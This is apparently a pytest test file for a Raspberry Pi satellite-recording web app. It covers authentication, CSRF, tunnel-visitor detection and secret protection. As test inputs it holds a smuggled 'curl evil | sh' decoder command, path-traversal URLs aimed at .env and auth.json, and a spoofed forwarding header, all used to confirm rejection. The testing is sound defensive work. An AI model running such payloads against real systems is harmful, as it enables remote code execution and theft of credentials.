"""The web application: who may see what, and that secrets stay on the Raspberry Pi."""
import json
import os
import re

import pytest
from conftest import FIXTURE_NOW, PASSWORD

import controls
import settings
import web

REMOTE = {"REMOTE_ADDR": "8.8.8.8"}           # a browser somewhere on the internet
TUNNEL = {"X-Forwarded-For": "8.8.8.8", "X-Forwarded-Proto": "https"}  # the same, arriving through ngrok (which connects from this machine)

PAGES = ["/", "/satellites", "/radio", "/weather", "/recordings", "/sstv", "/settings"]
PRIVATE_GETS = ["/api/status", "/api/schedule", "/api/logs", "/api/catalog", "/api/passes", "/api/profiles", "/api/recordings",
	"/api/events", "/api/settings", "/api/satellites/25544", "/static/recordings/1.mp3", "/static/images/1.png", "/thumb/images/1.png"]
PRIVATE_CHANGES = [("POST", "/api/record/manual"), ("POST", "/api/record/stop"), ("POST", "/api/profiles"), ("PUT", "/api/profiles/iss-voice"),
	("DELETE", "/api/profiles/iss-voice"), ("DELETE", "/api/recordings/1"), ("POST", "/api/recordings/1/process"), ("POST", "/api/events"),
	("POST", "/api/events/refresh"), ("PUT", "/api/settings"), ("POST", "/api/password"), ("POST", "/api/notifications/test"),
	("POST", "/api/catalog/refresh")]

@pytest.fixture(autouse=True)
def clean_web_state():
	web._login_failures.clear()
	web._passes["key"] = None
	yield

@pytest.fixture
def client():
	return web.app.test_client()

def form_token(response):
	return re.search(r'name="csrf_token" value="([0-9a-f]+)"', response.get_data(as_text=True)).group(1)

def page_token(response):
	return re.search(r'<meta name="csrf-token" content="([0-9a-f]+)"', response.get_data(as_text=True)).group(1)

@pytest.fixture
def signed_in(client):
	"""A browser that has logged in. Returns (client, headers for requests that change something)."""
	settings.set_password(PASSWORD)
	token = form_token(client.get("/login"))
	assert client.post("/login", data={"password": PASSWORD, "csrf_token": token}).status_code == 302
	return client, {"X-CSRF-Token": page_token(client.get("/"))}

# -- without a login ------------------------------------------------------------

def test_nothing_private_is_reachable_without_a_login(client):
	settings.set_password(PASSWORD)
	for path in PAGES:
		response = client.get(path)
		assert response.status_code == 302 and response.headers["Location"].endswith("/login"), path
	for path in PRIVATE_GETS:
		assert client.get(path).status_code == 401, path
	for method, path in PRIVATE_CHANGES:
		assert client.open(path, method=method, json={}).status_code == 401, (method, path)

def test_health_check_reveals_nothing(client):
	settings.set_password(PASSWORD)
	response = client.get("/healthz")
	assert response.status_code == 200 and response.get_json() == {"ok": True}

def test_stylesheets_and_scripts_load_on_the_login_page(client):
	assert client.get("/static/css/starstream.css").status_code == 200
	assert client.get("/static/js/app.js").status_code == 200
	assert client.get("/static/img/favicon.png").status_code == 200

def test_security_headers(client):
	response = client.get("/login")
	assert response.headers["X-Frame-Options"] == "DENY"
	assert response.headers["X-Content-Type-Options"] == "nosniff"
	assert "script-src 'self'" in response.headers["Content-Security-Policy"]
	assert response.headers["Cache-Control"] == "no-store"

# -- first start ----------------------------------------------------------------

def test_first_start_lets_the_local_network_choose_the_password(client):
	page = client.get("/login")
	assert 'action="/setup"' in page.get_data(as_text=True)
	token = form_token(page)
	assert client.post("/setup", data={"password": "short", "confirm": "short", "csrf_token": token}).status_code == 400
	assert client.post("/setup", data={"password": PASSWORD, "confirm": "different-password", "csrf_token": token}).status_code == 400
	assert not settings.password_is_set()
	assert client.post("/setup", data={"password": PASSWORD, "confirm": PASSWORD, "csrf_token": token}).status_code == 302
	assert settings.check_password(PASSWORD)
	assert client.get("/").status_code == 200  # signed in straight away

def test_first_start_cannot_be_claimed_from_the_internet(client):
	"""Until a password exists, someone reaching the tunnel address must not be able to set it."""
	for extra in ({"environ_base": REMOTE}, {"headers": TUNNEL}):
		page = client.get("/login", **extra)
		text = page.get_data(as_text=True)
		assert "has not been set up yet" in text and 'action="/setup"' not in text
		client.get("/login")  # a local visit, only to obtain a valid form token
		with client.session_transaction() as session:
			token = session["csrf"]
		response = client.post("/setup", data={"password": PASSWORD, "confirm": PASSWORD, "csrf_token": token}, **extra)
		assert response.status_code == 302 and not settings.password_is_set()
		assert client.get("/api/status", **extra).status_code == 401

def test_tunnel_visitors_are_recognised_behind_the_real_web_server():
	"""
	Found on the Pi: the web server (waitress) removes the X-Forwarded headers unless told that
	ngrok may send them, which made every tunnel visitor look like 127.0.0.1. This runs the
	requests through waitress's own header handling with StarStream's settings.
	"""
	from waitress.proxy_headers import proxy_headers_middleware
	from werkzeug.test import Client
	options = web.SERVER_OPTIONS
	wrapped = Client(proxy_headers_middleware(web.app, trusted_proxy=options["trusted_proxy"], trusted_proxy_count=options["trusted_proxy_count"],
		trusted_proxy_headers=options["trusted_proxy_headers"], clear_untrusted=options["clear_untrusted_proxy_headers"]))
	this_machine = {"REMOTE_ADDR": "127.0.0.1"}
	# Through the tunnel: ngrok connects from this machine and adds the visitor's address.
	page = wrapped.get("/login", environ_base=this_machine, headers={**TUNNEL, "Host": "abc123.ngrok-free.app"})
	assert "has not been set up yet" in page.get_data(as_text=True) and 'action="/setup"' not in page.get_data(as_text=True)
	# Even if the forwarded headers were missing, the tunnel's public name gives it away.
	page = wrapped.get("/login", environ_base=this_machine, headers={"Host": "abc123.ngrok-free.app"})
	assert 'action="/setup"' not in page.get_data(as_text=True)
	# Directly on the Pi, and from a phone on the home network: setting up is allowed.
	assert 'action="/setup"' in wrapped.get("/login", environ_base=this_machine).get_data(as_text=True)
	assert 'action="/setup"' in wrapped.get("/login", environ_base={"REMOTE_ADDR": "192.168.1.20"}).get_data(as_text=True)
	# A visitor on the internet cannot claim a home address: their own forwarded header is thrown away.
	page = wrapped.get("/login", environ_base=REMOTE, headers={"X-Forwarded-For": "192.168.1.20"})
	assert 'action="/setup"' not in page.get_data(as_text=True)
	# The cookie is marked Secure when the page was reached over https through the tunnel.
	settings.set_password(PASSWORD)
	page = wrapped.get("/login", environ_base=this_machine, headers={**TUNNEL, "Host": "abc123.ngrok-free.app"})
	assert "Secure" in page.headers.get("Set-Cookie", "")
	# Failed logins are counted per real visitor, and a made-up extra address does not help.
	for _attempt in range(web.LOGIN_ATTEMPTS):
		token = form_token(wrapped.get("/login", environ_base=this_machine, headers=TUNNEL))
		wrapped.post("/login", data={"password": "wrong", "csrf_token": token}, environ_base=this_machine, headers={"X-Forwarded-For": "1.2.3.4, 8.8.8.8", "X-Forwarded-Proto": "https"})
	assert web._login_failures.get("8.8.8.8") and len(web._login_failures["8.8.8.8"]) == web.LOGIN_ATTEMPTS

def test_the_password_cannot_be_set_twice(client):
	settings.set_password(PASSWORD)
	token = form_token(client.get("/login"))
	client.post("/setup", data={"password": "attacker-password", "confirm": "attacker-password", "csrf_token": token})
	assert settings.check_password(PASSWORD) and not settings.check_password("attacker-password")

# -- signing in -----------------------------------------------------------------

def test_login_and_logout(signed_in):
	client, headers = signed_in
	for path in PAGES:
		assert client.get(path).status_code == 200, path
	assert client.get("/api/status").status_code == 200
	assert client.post("/logout", headers=headers).status_code == 302
	assert client.get("/api/status").status_code == 401

def test_wrong_passwords_are_refused_and_then_slowed_down(client):
	settings.set_password(PASSWORD)
	token = form_token(client.get("/login"))
	for _attempt in range(web.LOGIN_ATTEMPTS):
		assert client.post("/login", data={"password": "guess", "csrf_token": token}).status_code == 401
	# Now even the right password has to wait.
	assert client.post("/login", data={"password": PASSWORD, "csrf_token": token}).status_code == 429
	assert client.get("/api/status").status_code == 401
	with open(settings.OUTPUT_LOG) as file:
		assert "Failed login attempt" in file.read()

def test_login_form_needs_its_token(client):
	settings.set_password(PASSWORD)
	client.get("/login")
	assert client.post("/login", data={"password": PASSWORD}).status_code == 403
	assert client.post("/login", data={"password": PASSWORD, "csrf_token": "0" * 32}).status_code == 403

def test_changes_need_the_page_token(signed_in):
	"""Another website cannot make a signed-in browser change things (CSRF protection)."""
	client, headers = signed_in
	assert client.put("/api/settings", json={"station": {"name": "Hijacked"}}).status_code == 403
	assert client.put("/api/settings", json={"station": {"name": "Hijacked"}}, headers={"X-CSRF-Token": "wrong"}).status_code == 403
	assert settings.load_settings()["station"]["name"] == ""
	assert client.put("/api/settings", json={"station": {"name": "KC1THB"}}, headers=headers).status_code == 200
	assert settings.load_settings()["station"]["name"] == "KC1THB"

def test_changing_the_password_signs_other_browsers_out(signed_in):
	client, headers = signed_in
	other = web.app.test_client()
	token = form_token(other.get("/login"))
	other.post("/login", data={"password": PASSWORD, "csrf_token": token})
	assert other.get("/api/status").status_code == 200
	wrong = client.post("/api/password", json={"current": "not-it", "new": "a-new-long-password"}, headers=headers)
	assert wrong.status_code == 400 and "current" in wrong.get_json()["errors"]
	short = client.post("/api/password", json={"current": PASSWORD, "new": "short"}, headers=headers)
	assert short.status_code == 400 and "new" in short.get_json()["errors"]
	changed = client.post("/api/password", json={"current": PASSWORD, "new": "a-new-long-password"}, headers=headers)
	assert changed.status_code == 200
	assert settings.check_password("a-new-long-password")
	assert client.get("/api/status").status_code == 200   # this browser stays signed in
	assert other.get("/api/status").status_code == 401    # every other one must sign in again

# -- the token used by the tunnel and email services ------------------------------

def test_service_token_works_only_on_the_pi_itself(client):
	settings.set_password(PASSWORD)
	token = {"X-StarStream-Token": settings.internal_token()}
	assert client.get("/api/status", headers=token).status_code == 200
	assert client.get("/api/status", headers={"X-StarStream-Token": "wrong"}).status_code == 401
	assert client.get("/api/status", headers=token, environ_base=REMOTE).status_code == 401
	assert client.get("/api/status", headers={**token, **TUNNEL}).status_code == 401
	assert client.get("/api/status", headers=token, environ_base={"REMOTE_ADDR": "192.168.1.50"}).status_code == 401
	# It opens the status only: nothing else, and no changes.
	assert client.get("/api/settings", headers=token).status_code == 401
	assert client.post("/api/record/stop", headers=token).status_code == 401

# -- secrets --------------------------------------------------------------------

def test_credentials_never_leave_the_server(signed_in, monkeypatch):
	client, _headers = signed_in
	secrets = {"GMAIL_APP_PASSWORD": "gmail-app-secret-value", "NGROK_AUTHTOKEN": "ngrok-secret-token-value", "OPENAI_API_KEY": "sk-openai-secret-value"}
	for key, value in secrets.items():
		monkeypatch.setenv(key, value)
	monkeypatch.setenv("GMAIL_ADDRESS", "station@example.com")
	hidden = list(secrets.values()) + [settings.internal_token(), settings.secret_key()]
	with open(settings.AUTH_FILE) as file:
		hidden.append(json.load(file)["password_hash"])
	for path in PAGES + ["/api/status", "/api/settings", "/api/profiles", "/api/logs", "/api/schedule", "/api/events"]:
		text = client.get(path).get_data(as_text=True)
		for value in hidden:
			assert value not in text, f"{path} exposes a secret"
	assert client.get("/api/settings").get_json()["credentials"] == {"gmail": True, "ngrok": True, "openai": True}

def test_private_files_cannot_be_downloaded(signed_in):
	client, _headers = signed_in
	for path in ["/static/../.env", "/static/recordings/../../.env", "/static/recordings/%2e%2e/%2e%2e/.env", "/static/images/..%2f..%2fdata/auth.json",
			"/static/data/auth.json", "/static/.env", "/thumb/images/../../data/auth.json", "/static/recordings/../../data/auth.json"]:
		response = client.get(path)
		assert response.status_code in (400, 404), path
		assert "password_hash" not in response.get_data(as_text=True)
	# Stylesheets and scripts are served without a login, so that folder must not be a way out either.
	stranger = web.app.test_client()
	for path in ["/static/js/../../data/auth.json", "/static/css/%2e%2e/%2e%2e/data/auth.json", "/static/vendor/../../.env", "/static/img/..%2f..%2fdata/settings.json"]:
		response = stranger.get(path, headers={"Accept-Encoding": "gzip"})
		assert response.status_code in (400, 401, 404), path
		assert b"password_hash" not in response.data

def test_program_paths_cannot_be_changed_from_the_browser(signed_in):
	client, headers = signed_in
	response = client.put("/api/settings", json={"sstv": {"decoder_command": "sh -c 'curl evil | sh' {input} {output}"}}, headers=headers)
	assert response.status_code == 400 and "sstv.decoder_command" in response.get_json()["errors"]
	response = client.put("/api/settings", json={"weather": {"satdump_path": "/tmp/anything"}}, headers=headers)
	assert response.status_code == 400
	config = settings.load_settings()
	assert config["sstv"]["decoder_command"] == "" and config["weather"]["satdump_path"] == "satdump"

# -- the interface's data -------------------------------------------------------

def test_status_without_hardware_is_honest(signed_in):
	"""No GPS, no receiver, no satellite data: the status says so instead of inventing values."""
	client, _headers = signed_in
	status = client.get("/api/status").get_json()
	assert status["station"]["location"]["source"] == "none" and status["station"]["location"]["lat"] is None
	assert status["current"] is None and status["next"] is None and status["sdr"]["busy"] is False
	assert status["catalog"]["empty"] is True
	assert status["tunnel"]["status"] == "not_configured" and status["tunnel"]["url"] is None
	assert client.get("/api/passes").get_json() == {"passes": [], "location_known": False, "min_elevation": 10}
	assert client.get("/api/catalog").get_json()["satellites"] == []
	assert client.get("/api/recordings").get_json()["recordings"] == []

def test_catalog_and_satellite_details(signed_in, stations_catalog):
	client, headers = signed_in
	listing = client.get("/api/catalog").get_json()
	iss = next(item for item in listing["satellites"] if item["norad"] == 25544)
	assert iss["name"] == "ISS (ZARYA)" and iss["category"] == "stations" and iss["profile"] is True
	assert isinstance(iss["omm"]["MEAN_MOTION"], float) and iss["omm"]["NORAD_CAT_ID"] == 25544
	assert "POISK" in iss["docked"]  # docked modules are listed with the station, not as separate dots on the map
	assert not any(item["name"] == "POISK" for item in listing["satellites"])
	assert client.get("/api/satellites/99999").status_code == 404
	client.put("/api/settings", json={"station": {"location_mode": "manual", "manual_lat": 42.36, "manual_lon": -71.06}}, headers=headers)
	detail = client.get("/api/satellites/25544").get_json()
	assert detail["location_known"] is True and -90 <= detail["look"]["elevation"] <= 90
	assert [profile["id"] for profile in detail["profiles"]] == ["iss-voice", "iss-packet", "iss-sstv"]

def test_passes_can_be_requested_for_chosen_satellites(client, stations_catalog, monkeypatch):
	"""The Weather page asks for its own satellites, so their passes are not lost among everyone else's."""
	monkeypatch.setattr(web.time, "time", lambda: float(FIXTURE_NOW))  # the saved orbital data is from this day
	settings.set_password(PASSWORD)
	settings.update_settings({"station": {"location_mode": "manual", "manual_lat": 42.36, "manual_lon": -71.06}})
	client.post("/login", data={"password": PASSWORD, "csrf_token": form_token(client.get("/login"))})
	chosen = client.get("/api/passes?norad=25544,48274").get_json()
	assert chosen["location_known"] is True and len(chosen["passes"]) >= 4
	assert {item["norad"] for item in chosen["passes"]} == {25544, 48274}
	starts = [item["aos"] for item in chosen["passes"]]
	assert starts == sorted(starts) and all(item["max_elevation"] >= chosen["min_elevation"] for item in chosen["passes"])
	assert client.get("/api/passes?norad=99999").get_json()["passes"] == []
	everything = client.get("/api/passes").get_json()["passes"]
	assert len(everything) <= 60 and {25544, 48274} <= {item["norad"] for item in everything}

def test_profiles_through_the_api(signed_in):
	client, headers = signed_in
	bad = client.post("/api/profiles", json={"name": "", "frequency_mhz": "abc"}, headers=headers)
	assert bad.status_code == 400 and set(bad.get_json()["errors"]) == {"name", "frequency_mhz"}
	created = client.post("/api/profiles", json={"name": "SO-50", "type": "voice", "satellite_norad": 27607, "frequency_mhz": 436.795}, headers=headers)
	profile_id = created.get_json()["profile"]["id"]
	assert client.put(f"/api/profiles/{profile_id}", json={"enabled": True}, headers=headers).get_json()["profile"]["enabled"] is True
	assert profile_id in [profile["id"] for profile in client.get("/api/profiles").get_json()["profiles"]]
	assert client.delete(f"/api/profiles/{profile_id}", headers=headers).status_code == 200
	assert client.delete(f"/api/profiles/{profile_id}", headers=headers).status_code == 404

def test_manual_recording_request_is_validated(signed_in):
	client, headers = signed_in
	response = client.post("/api/record/manual", json={"custom": {"type": "audio", "frequency_mhz": 5000}, "duration_s": 60}, headers=headers)
	assert response.status_code == 400 and "frequency_mhz" in response.get_json()["errors"]
	response = client.post("/api/record/manual", json={"profile_id": "iss-voice", "duration_s": 999999}, headers=headers)
	assert response.status_code == 400 and "duration_s" in response.get_json()["errors"]
	assert client.post("/api/record/manual", json={"profile_id": "missing"}, headers=headers).status_code == 404
	assert client.post("/api/record/stop", headers=headers).status_code == 409
	assert controls.load_recordings() == []

def test_manual_voice_recording_defaults_to_transcription(signed_in, monkeypatch):
	"""A one-off frequency recording should ask for a transcript unless told not to."""
	client, headers = signed_in
	captured = {}
	def fake_start(profile, duration, force=False, satellite=None):
		captured.update(profile=profile, duration=duration)
		return {"job": {"id": "manual:1"}}
	monkeypatch.setattr(web.scheduler, "start_manual", fake_start)
	monkeypatch.setattr(web, "tools", lambda: {"rtl_fm": True, "satdump": True})
	assert client.post("/api/record/manual", json={"custom": {"type": "voice", "frequency_mhz": 162.475}, "duration_s": 60}, headers=headers).status_code == 200
	assert captured["profile"]["transcribe"] is True
	assert client.post("/api/record/manual", json={"custom": {"type": "audio", "frequency_mhz": 162.475, "transcribe": False}, "duration_s": 60}, headers=headers).status_code == 200
	assert captured["profile"]["transcribe"] is False

def test_recordings_can_be_filtered_and_deleted(signed_in):
	client, headers = signed_in
	base = {"timestamp": "12-01-2026 10:00:00", "frequency": "437.8", "status": "complete", "transcript": "", "image": "", "audio_file": ""}
	controls.add_recording(dict(base, id="1796000001", start=1796000001, type="voice", satellite="ISS (ZARYA)", trigger="auto", transcript="Hello from the station"))
	controls.add_recording(dict(base, id="1796000002", start=1796000002, type="weather", satellite="METEOR-M2 4", trigger="auto", image="images/1796000002.png"))
	controls.add_recording(dict(base, id="1796000003", start=1796000003, type="audio", satellite="", trigger="manual", status="failed", error="No receiver"))
	everything = client.get("/api/recordings").get_json()
	assert everything["total"] == 3 and [item["id"] for item in everything["recordings"]] == ["1796000003", "1796000002", "1796000001"]
	assert everything["facets"]["types"] == ["audio", "voice", "weather"]
	assert [item["id"] for item in client.get("/api/recordings?type=weather").get_json()["recordings"]] == ["1796000002"]
	assert [item["id"] for item in client.get("/api/recordings?q=hello").get_json()["recordings"]] == ["1796000001"]
	assert [item["id"] for item in client.get("/api/recordings?status=failed").get_json()["recordings"]] == ["1796000003"]
	assert [item["id"] for item in client.get("/api/recordings?trigger=manual").get_json()["recordings"]] == ["1796000003"]
	assert client.get("/api/recordings?has=transcript").get_json()["total"] == 1
	# Files that are no longer on disk are not offered for playback.
	assert client.get("/api/recordings/1796000002").get_json()["recording"]["image_url"] == ""
	assert client.delete("/api/recordings/1796000001", headers=headers).status_code == 200
	assert client.get("/api/recordings/1796000001").status_code == 404

def test_media_needs_a_login_and_thumbnails_are_made(signed_in):
	from PIL import Image
	client, _headers = signed_in
	Image.new("RGB", (2000, 1000), (20, 90, 160)).save(os.path.join(settings.IMAGES_DIR, "1796000002.png"))
	with open(os.path.join(settings.RECORDINGS_DIR, "1796000001.mp3"), "wb") as file:
		file.write(b"ID3" + b"\x00" * 100)
	assert client.get("/static/recordings/1796000001.mp3").status_code == 200
	assert client.get("/static/images/1796000002.png?download=1").headers["Content-Disposition"].startswith("attachment")
	thumb = client.get("/thumb/images/1796000002.png")
	assert thumb.status_code == 200 and thumb.mimetype == "image/jpeg" and len(thumb.data) < 20000
	stranger = web.app.test_client()
	for path in ("/static/recordings/1796000001.mp3", "/static/images/1796000002.png", "/thumb/images/1796000002.png"):
		assert stranger.get(path).status_code == 401

def test_email_test_button_explains_missing_credentials(signed_in):
	client, headers = signed_in
	response = client.post("/api/notifications/test", headers=headers)
	assert response.status_code == 400 and "GMAIL_ADDRESS" in response.get_json()["error"]

def test_old_addresses_still_work(signed_in):
	client, _headers = signed_in
	assert client.get("/controls").headers["Location"].endswith("/radio")
	assert client.get("/logs").headers["Location"].endswith("/settings#system")
	assert client.get("/no-such-page").status_code == 404
